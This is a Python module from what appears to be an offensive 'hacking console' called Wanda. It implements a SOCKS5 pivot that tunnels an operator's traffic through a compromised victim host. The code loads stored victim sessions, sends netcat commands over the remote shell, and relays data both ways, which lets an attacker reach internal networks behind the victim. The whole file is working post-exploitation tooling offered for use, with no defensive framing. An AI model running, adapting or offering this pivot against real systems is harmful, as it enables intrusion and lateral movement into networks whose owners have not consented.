# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_socks_pivot.py — NEW FILE. SOCKS5 pivot through compromised host.
import socket
import select
import struct
import threading
import time
import json
import os
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_socks_pivot",
    "category": "session",
    "description": "SOCKS5 pivot — tunnel traffic through compromised session",
    "short_desc": "SOCKS5 pivot",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "LPORT": "1080",
    "TIMEOUT": "30",
}
REQUIRED = ["SESSION_ID"]

_sessions_active = []


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def _recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def _read_cstring(sock):
    buf = b""
    while True:
        ch = sock.recv(1)
        if not ch:
            return None
        buf += ch
        if ch == b"\x00":
            return buf[:-1]


def _handle_client(client_sock, cmd_conn, target_host, target_port, timeout):
    """Handle one SOCKS5 client — send commands through the victim session."""
    try:
        client_sock.settimeout(timeout)
        cmd_conn.settimeout(timeout)

        # send command to victim: nc target_host target_port
        # NOTE: target_host is used as literal in the command
        if not target_host.replace(".", "").replace("-", "").replace(":", "").isalnum():
            client_sock.close()
            return

        cmd = f"nc {target_host} {target_port} 2>&1\n"
        cmd_conn.sendall(cmd.encode())
        time.sleep(0.2)

        # bidirectional relay
        while True:
            r, _, _ = select.select([client_sock, cmd_conn], [], [], timeout)
            if not r:
                break
            for sock in r:
                try:
                    data = sock.recv(4096)
                    if not data:
                        return
                    if sock is client_sock:
                        cmd_conn.sendall(data)
                    else:
                        client_sock.sendall(data)
                except Exception:
                    return
    except Exception:
        pass
    finally:
        try:
            client_sock.close()
        except Exception:
            pass


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    lport = int(options.get("LPORT", "1080"))
    timeout = int(options.get("TIMEOUT", "30"))

    module("SOCKS5 PIVOT")
    info(f"Session: {sid}")
    info(f"Local SOCKS port: {lport}")

    session = _find_session(sid)
    if not session:
        err(f"session '{sid}' not found")
        return

    target = session["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)
    info(f"Victim: {target}")

    # start SOCKS5 server
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(0.5)
    try:
        srv.bind(("127.0.0.1", lport))
        srv.listen(5)
    except Exception as e:
        err(f"cannot bind SOCKS port {lport}: {e}")
        return

    found(f"SOCKS5 listening on 127.0.0.1:{lport}")
    info("configure your tools: socks5h://127.0.0.1:" + str(lport))
    divider()
    info("waiting for SOCKS clients — Ctrl+C to stop")

    def _socks_handle():
        try:
            client, addr = srv.accept()
            info(f"[+] SOCKS client: {addr[0]}:{addr[1]}")
        except Exception:
            return

        try:
            client.settimeout(timeout)
            # SOCKS5 greeting
            greeting = _recv_exact(client, 2)
            if not greeting or greeting[0] != 5:
                client.close()
                return
            nmethods = greeting[1]
            _ = _recv_exact(client, nmethods)
            client.sendall(b"\x05\x00")  # no auth

            # connection request
            req = _recv_exact(client, 4)
            if not req or req[0] != 5 or req[1] != 1:  # only CONNECT
                client.close()
                return
            atyp = req[3]
            if atyp == 1:  # IPv4
                target_ip = _recv_exact(client, 4)
                target_host = socket.inet_ntoa(target_ip)
            elif atyp == 3:  # domain
                len_byte = _recv_exact(client, 1)
                domain = _recv_exact(client, len_byte[0])
                target_host = domain.decode("utf-8", "ignore")
            elif atyp == 4:  # IPv6
                ip = _recv_exact(client, 16)
                target_host = socket.inet_ntop(socket.AF_INET6, ip)
            else:
                client.close()
                return
            port_bytes = _recv_exact(client, 2)
            target_port = struct.unpack(">H", port_bytes)[0]

            info(f"[*] SOCKS5 CONNECT: {target_host}:{target_port}")

            # connect to victim's session socket
            try:
                cmd_conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                cmd_conn.settimeout(10)
                cmd_conn.connect((host, port))
            except Exception as e:
                warn(f"cannot connect to session: {e}")
                client.sendall(b"\x05\x01\x00\x01\x00\x00\x00\x00\x00\x00")
                client.close()
                return

            # SOCKS5 reply — success
            client.sendall(b"\x05\x00\x00\x01\x00\x00\x00\x00\x00\x00")

            _handle_client(client, cmd_conn, target_host, target_port, timeout)
            cmd_conn.close()
        except Exception as e:
            warn(f"SOCKS client error: {e}")
            try:
                client.close()
            except Exception:
                pass

    try:
        while True:
            _socks_handle()
    except KeyboardInterrupt:
        info("\n[*] stopping SOCKS5 server")

    srv.close()
    success("SOCKS5 pivot stopped")
    info("note: works best with single-session pivot — for multi-hop use ssh -D")
